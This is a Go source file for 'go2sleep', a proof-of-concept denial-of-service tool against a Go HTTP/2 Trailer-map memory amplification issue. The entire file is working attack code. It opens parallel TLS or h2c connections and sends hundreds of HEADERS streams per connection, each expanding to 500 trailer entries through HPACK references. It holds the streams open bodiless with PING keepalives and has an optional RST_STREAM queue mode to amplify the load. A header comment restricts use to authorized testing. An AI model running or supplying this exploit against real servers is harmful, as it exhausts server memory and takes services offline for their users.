// go2sleep is a PoC for the Go HTTP/2 Trailer-map memory amplification issue.
// It sends 250 streams per connection whose Trailer declaration expands to 500
// Request.Trailer entries, and holds the connections open without a body.
//
// Only use this against systems you own or are authorized to test.
package main

import (
	"bytes"
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"

	"golang.org/x/net/http2/hpack"
)

const preface = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

// pingInterval is how long a held connection may stay silent, and how long a
// PING may go unanswered, before the peer is considered gone.
const pingInterval = 5 * time.Second

type config struct {
	target      *url.URL
	conns       int
	streams     int
	queued      int
	names       int
	bodyHeaders bool
	queue       bool
	insecure    bool
	timeout     time.Duration
	delay       time.Duration
	verbose     bool
}

func frame(typ, flags byte, streamID uint32, payload []byte) []byte {
	b := make([]byte, 9+len(payload))
	b[0] = byte(len(payload) >> 16)
	b[1] = byte(len(payload) >> 8)
	b[2] = byte(len(payload))
	b[3] = typ
	b[4] = flags
	binary.BigEndian.PutUint32(b[5:], streamID&0x7fffffff)
	copy(b[9:], payload)
	return b
}

func makeNames(n int) []string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz"
	if n > len(alphabet)*len(alphabet) {
		panic("too many names for two-character alphabet")
	}
	names := make([]string, 0, n)
	for i := 0; i < n; i++ {
		names = append(names, string([]byte{alphabet[i/len(alphabet)], alphabet[i%len(alphabet)]}))
	}
	return names
}

// buildBlocks returns the HEADERS block that inserts the Trailer declaration
// into the HPACK dynamic table, and one that references it.
func buildBlocks(cfg config) (first, ref []byte, trailerVal string) {
	trailerVal = strings.Join(makeNames(cfg.names), ",")
	var buf bytes.Buffer
	enc := hpack.NewEncoder(&buf)
	enc.SetMaxDynamicTableSize(4096)

	write := func() []byte {
		start := buf.Len()
		enc.WriteField(hpack.HeaderField{Name: ":method", Value: "POST"})
		enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: cfg.target.Scheme})
		path := cfg.target.RequestURI()
		if path == "" {
			path = "/"
		}
		enc.WriteField(hpack.HeaderField{Name: ":path", Value: path})
		enc.WriteField(hpack.HeaderField{Name: ":authority", Value: cfg.target.Host})
		if cfg.bodyHeaders {
			enc.WriteField(hpack.HeaderField{Name: "content-type", Value: "application/json"})
			enc.WriteField(hpack.HeaderField{Name: "content-length", Value: "1"})
		}
		enc.WriteField(hpack.HeaderField{Name: "trailer", Value: trailerVal})
		return append([]byte(nil), buf.Bytes()[start:]...)
	}
	first = write()
	ref = write()
	return first, ref, trailerVal
}

func dial(cfg config) (net.Conn, error) {
	host := cfg.target.Hostname()
	port := cfg.target.Port()
	if port == "" {
		if cfg.target.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(host, port)
	d := net.Dialer{Timeout: cfg.timeout}
	if cfg.target.Scheme == "http" {
		return d.Dial("tcp", addr)
	}
	td := &net.Dialer{Timeout: cfg.timeout}
	conn, err := tls.DialWithDialer(td, "tcp", addr, &tls.Config{
		ServerName:         host,
		NextProtos:         []string{"h2"},
		MinVersion:         tls.VersionTLS12,
		InsecureSkipVerify: cfg.insecure,
	})
	if err != nil {
		return nil, err
	}
	if got := conn.ConnectionState().NegotiatedProtocol; got != "h2" {
		conn.Close()
		return nil, fmt.Errorf("server negotiated %q, not h2", got)
	}
	return conn, nil
}

// handshake sends the client preface and settings, then waits for the server
// SETTINGS frame.
func handshake(c net.Conn, cfg config) error {
	if _, err := c.Write([]byte(preface)); err != nil {
		return err
	}
	if _, err := c.Write(frame(0x4, 0, 0, nil)); err != nil {
		return err
	}
	c.SetReadDeadline(time.Now().Add(cfg.timeout))
	var h [9]byte
	for {
		if _, err := io.ReadFull(c, h[:]); err != nil {
			return err
		}
		// An HTTP/1.1-only server answers the preface with a status line.
		if bytes.HasPrefix(h[:], []byte("HTTP/")) {
			return fmt.Errorf("target answered with HTTP/1.x; this tool requires HTTP/2 (ALPN h2 for https, h2c prior knowledge for http)")
		}
		n := int(h[0])<<16 | int(h[1])<<8 | int(h[2])
		payload := make([]byte, n)
		if _, err := io.ReadFull(c, payload); err != nil {
			return err
		}
		typ, flags := h[3], h[4]
		if typ == 0x4 && flags&0x1 == 0 { // server SETTINGS (not ACK)
			// Inspect SETTINGS_HEADER_TABLE_SIZE (id 1) if present.
			for i := 0; i+6 <= len(payload); i += 6 {
				id := binary.BigEndian.Uint16(payload[i : i+2])
				val := binary.BigEndian.Uint32(payload[i+2 : i+6])
				if id == 1 && val < 4096 && cfg.verbose {
					fmt.Fprintf(os.Stderr, "[warn] server HEADER_TABLE_SIZE=%d; dynamic Trailer reference may not fit\n", val)
				}
			}
			// ACK the server settings.
			if _, err := c.Write(frame(0x4, 0x1, 0, nil)); err != nil {
				return err
			}
			break
		}
	}
	c.SetReadDeadline(time.Time{})
	return nil
}

func runConn(id int, cfg config, first, ref []byte, wg *sync.WaitGroup) {
	defer wg.Done()
	c, err := dial(cfg)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[conn %d] dial: %v\n", id, err)
		return
	}
	defer c.Close()
	if err := handshake(c, cfg); err != nil {
		fmt.Fprintf(os.Stderr, "[conn %d] handshake: %v\n", id, err)
		return
	}

	var out bytes.Buffer
	out.Write(frame(0x1, 0x4, 1, first))
	for i := 1; i < cfg.streams; i++ {
		out.Write(frame(0x1, 0x4, uint32(2*i+1), ref))
	}

	if cfg.queue {
		time.Sleep(cfg.delay)
		// Free the active slot; the handler must ignore RST_STREAM.
		for i := 0; i < cfg.streams; i++ {
			out.Write(frame(0x3, 0, uint32(2*i+1), []byte{0, 0, 0, 8}))
		}
		for i := 0; i < cfg.queued; i++ {
			sid := uint32(2*(cfg.streams+i) + 1)
			out.Write(frame(0x1, 0x4, sid, ref))
			out.Write(frame(0x3, 0, sid, []byte{0, 0, 0, 8}))
		}
	}

	if _, err := c.Write(out.Bytes()); err != nil {
		fmt.Fprintf(os.Stderr, "[conn %d] write: %v\n", id, err)
		return
	}
	queued := 0
	if cfg.queue {
		queued = cfg.queued
	}
	fmt.Printf("[conn %d] %s target=%s streams=%d queued=%d wire=%d bytes\n",
		id, cfg.target.Scheme, cfg.target.Host, cfg.streams, queued, out.Len())

	// Hold the socket open; the server is blocked on the request body. Probe a
	// silent peer with PING so a dead target ends the run instead of hanging.
	buf := make([]byte, 32<<10)
	ping := frame(0x6, 0, 0, []byte{0, 0, 0, 0, 0, 0, 0, 1})
	if _, err := c.Write(ping); err != nil {
		fmt.Fprintf(os.Stderr, "[conn %d] closed: %v\n", id, err)
		return
	}
	probed := true
	for {
		c.SetReadDeadline(time.Now().Add(pingInterval))
		_, err := c.Read(buf)
		if err == nil {
			probed = false
			continue
		}
		if ne, ok := err.(net.Error); !ok || !ne.Timeout() {
			fmt.Fprintf(os.Stderr, "[conn %d] closed: %v\n", id, err)
			return
		}
		if probed {
			fmt.Fprintf(os.Stderr, "[conn %d] target gone: no PING reply\n", id)
			return
		}
		if _, err := c.Write(ping); err != nil {
			fmt.Fprintf(os.Stderr, "[conn %d] closed: %v\n", id, err)
			return
		}
		probed = true
	}
}

func main() {
	conns := flag.Int("conns", 10, "parallel HTTP/2 connections")
	streams := flag.Int("streams", 250, "active streams per connection (max 250)")
	queued := flag.Int("queued", 1000, "queued requests in -queue mode (max 1000)")
	names := flag.Int("names", 500, "Trailer names per request (max 500)")
	bodyHeaders := flag.Bool("body-headers", true, "add content-type/content-length to mimic a JSON POST")
	queue := flag.Bool("queue", false, "use reset-queue mode (needs a slow handler that ignores RST)")
	insecure := flag.Bool("insecure", false, "skip TLS certificate verification")
	timeout := flag.Duration("timeout", 10*time.Second, "dial/TLS/settings timeout")
	delay := flag.Duration("delay", 300*time.Millisecond, "wait before resetting active streams in queue mode")
	verbose := flag.Bool("verbose", false, "print additional diagnostics")
	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, "usage: go2sleep [flags] <https://host/path>\n\n")
		flag.PrintDefaults()
	}
	flag.Parse()
	if flag.NArg() != 1 {
		flag.Usage()
		os.Exit(2)
	}
	raw := flag.Arg(0)
	u, err := url.Parse(raw)
	if err != nil || (u.Scheme != "https" && u.Scheme != "http") || u.Host == "" {
		fmt.Fprintf(os.Stderr, "invalid target URL %q: need http(s)://host/path\n", raw)
		os.Exit(2)
	}
	if u.User != nil {
		fmt.Fprintln(os.Stderr, "userinfo in URL is not supported (it would be sent as :authority)")
		os.Exit(2)
	}
	if *names < 1 || *names > 500 {
		fmt.Fprintln(os.Stderr, "-names must be 1..500")
		os.Exit(2)
	}
	if *streams < 1 || *streams > 250 {
		fmt.Fprintln(os.Stderr, "-streams must be 1..250")
		os.Exit(2)
	}
	if *conns < 1 {
		fmt.Fprintln(os.Stderr, "-conns must be >=1")
		os.Exit(2)
	}
	if *queued < 0 || *queued > 1000 {
		fmt.Fprintln(os.Stderr, "-queued must be 0..1000")
		os.Exit(2)
	}

	cfg := config{
		target:      u,
		conns:       *conns,
		streams:     *streams,
		queued:      *queued,
		names:       *names,
		bodyHeaders: *bodyHeaders,
		queue:       *queue,
		insecure:    *insecure,
		timeout:     *timeout,
		delay:       *delay,
		verbose:     *verbose,
	}
	first, ref, tv := buildBlocks(cfg)
	fmt.Printf("[go2sleep] target=%s scheme=%s path=%s\n", u.Host, u.Scheme, u.RequestURI())
	fmt.Printf("[go2sleep] trailer value=%d bytes, first=%d bytes, ref=%d bytes, mode=%s, conns=%d\n",
		len(tv), len(first), len(ref), map[bool]string{false: "active", true: "queue"}[cfg.queue], cfg.conns)

	var wg sync.WaitGroup
	for i := 0; i < cfg.conns; i++ {
		wg.Add(1)
		go runConn(i+1, cfg, first, ref, &wg)
	}
	wg.Wait()
}
